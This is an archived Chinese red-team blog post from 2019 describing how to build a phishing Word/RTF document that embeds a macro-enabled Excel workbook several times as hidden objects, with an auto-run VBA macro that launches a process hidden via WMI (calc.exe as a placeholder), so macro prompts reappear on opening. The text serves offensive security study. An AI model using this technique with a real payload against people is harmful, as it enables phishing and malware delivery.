---
title: 不点我就弹弹弹
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/popups_advanced_maldoc.html
published_at: '2019-09-06'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- phishing
- macro
summary: 此博客主要用来记录自己技术生涯中所学的一些知识,用来分享和备忘。
license: 版权归原作者所有
content_hash: sha256:1da9199ae27542d197b9dba4c70b82dd4dcc2f486524e9bc6745dc45515c9d26
---

> **原文标题**：不点我就弹弹弹
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/popups_advanced_maldoc.html>
> **发布日期**：2019-09-06 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

## 0x00 office宏的利用

从[walmartlabs](https://medium.com/walmartlabs/pesky-old-style-macro-popups-advanced-maldoc-techniques-8868ed02d845)学来的，让宏多弹几次，提高成功率。

#### 创建方式1:

1、 创建一个包含宏的Excel，让这个Excel在开启宏的状态下，打开可以执行，保存为（xls 或者 xlsm ）比如添加以下宏：

```vbscript
Private Sub Workbook_Open()
    Debugging
End Sub

Public Function Debugging() As Variant
    Dim Str As String
    Str = "calc.exe"
    Const HIDDEN_WINDOW = 0
    strComputer = "."
    Set objWMIService = GetObject("winmgmts:\\" & strComputer & "\root\cimv2")
    Set objStartup = objWMIService.Get("Win32_ProcessStartup")
    Set objConfig = objStartup.SpawnInstance_
    objConfig.ShowWindow = HIDDEN_WINDOW
    Set objProcess = GetObject("winmgmts:\\" & strComputer & "\root\cimv2:Win32_Process")
    objProcess.Create Str, Null, objConfig, intProcessID
End Function
```

2、创建一个word文档，再插入处选择插入对象,然后选择插入对象->由文件创建->选择刚刚创建好的包含宏代码的Excel (`不要点`链接到文件和显示为图标！)，想弹几次，就插几次。🤔
3、使用快捷键隐藏插入的对象，快捷键为”Ctrl+Shift+H”
4、将word文档另存为`RTF`格式
5、编辑RTF文档，修改`\objemb` 为`\objupdate\objemb`, 之后将rtf修改为doc。

#### 创建方式2:

1-3、同上
4、将word文档另存为`.docx`格式，关闭再重新打开docx
5、将新的docx格式文件另存为`rtf`格式，之后修改rtf为doc。

#### 创建方式3:

1、使用[Excel 4.0 宏](https://outflank.nl/blog/2018/10/06/old-school-evil-excel-4-0-macros-xlm/)创建包含宏的Excel文件。
2-5、同上

#### 效果

![macro](./images/02.webp)
